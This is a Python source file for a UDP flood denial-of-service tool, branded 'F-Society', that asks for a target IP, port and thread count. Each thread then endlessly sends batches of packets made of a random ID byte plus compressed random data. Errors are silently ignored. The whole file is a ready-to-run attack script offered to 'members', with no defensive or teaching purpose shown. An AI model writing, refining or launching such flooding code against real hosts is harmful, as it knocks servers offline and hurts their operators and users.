import socket
import time
import os
import random
import zlib
import threading

# Code Written By @Hydra-0.0.0
# For F-Society members only.

def ngahhflooder(target_ip, target_port):
  pids = [
    b'\x01', b'\x05', b'\x07', b'\x84', b'\x13', b'\x80', b'\x09'
  ]
  while True:
    try:
      s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
      for i in range(300):
        bytelen = random.randint(512, 1024)
        data = os.urandom(bytelen)
        compressed_bytes = zlib.compress(data, level=9)
        pid = random.choice(pids)
        packet = pid + compressed_bytes
        s.sendto(packet, (target_ip, target_port))
      s.close()
    except Exception as e:
      pass # F-Society V1 by Hydra

banner = """
___________           _________              .__        __          
\_   _____/          /   _____/ ____   ____ |__| _____/  |_ ___.__. 
 |    __)  ______    \_____  \ /  _ \_/ ___\|  |/ __ \   __<   |  | 
 |     \  /_____/    /        (  <_> )  \___|  \  ___/|  |  \___  | 
 \___  /            /_______  /\____/ \___  >__|\___  >__|  / ____| 
     \/                     \/            \/        \/      \/      
      Coded By @Hydra-0.0.0 - For F-Society members only.
"""

os.system("clear")
print(banner)
print(" ")

try:
  target_ip = input("[‽] Target IP: ")
  target_port = int(input("[‽] Target Port: "))
  thrdc = int(input("[‽] Threads (Def 100): "))
  
  print("\n[F-Society] Attack will start when all threads are ready...")
  
  for i in range(thrdc):
    t = threading.Thread(target=ngahhflooder, args=(target_ip, target_port), daemon=True)
    t.start()
    
  os.system("clear")
  print(banner)
  print(" ")
  print(">> ATTACK STARTED! #F-Society <<")
  print("-" * 40)
  print(f"Target IP   : {target_ip}")
  print(f"Target Port : {target_port}")
  print(f"Threads     : {thrdc}")
  print("-" * 40)
  print("Use CTRL + C to Stop.")
  
  while True:
    time.sleep(1)
    
except ValueError:
  print("\n[F-Society] Error: Please enter valid numbers!")
except KeyboardInterrupt:
  print("\n[F-Society] Operation stopped by user. Exiting...")
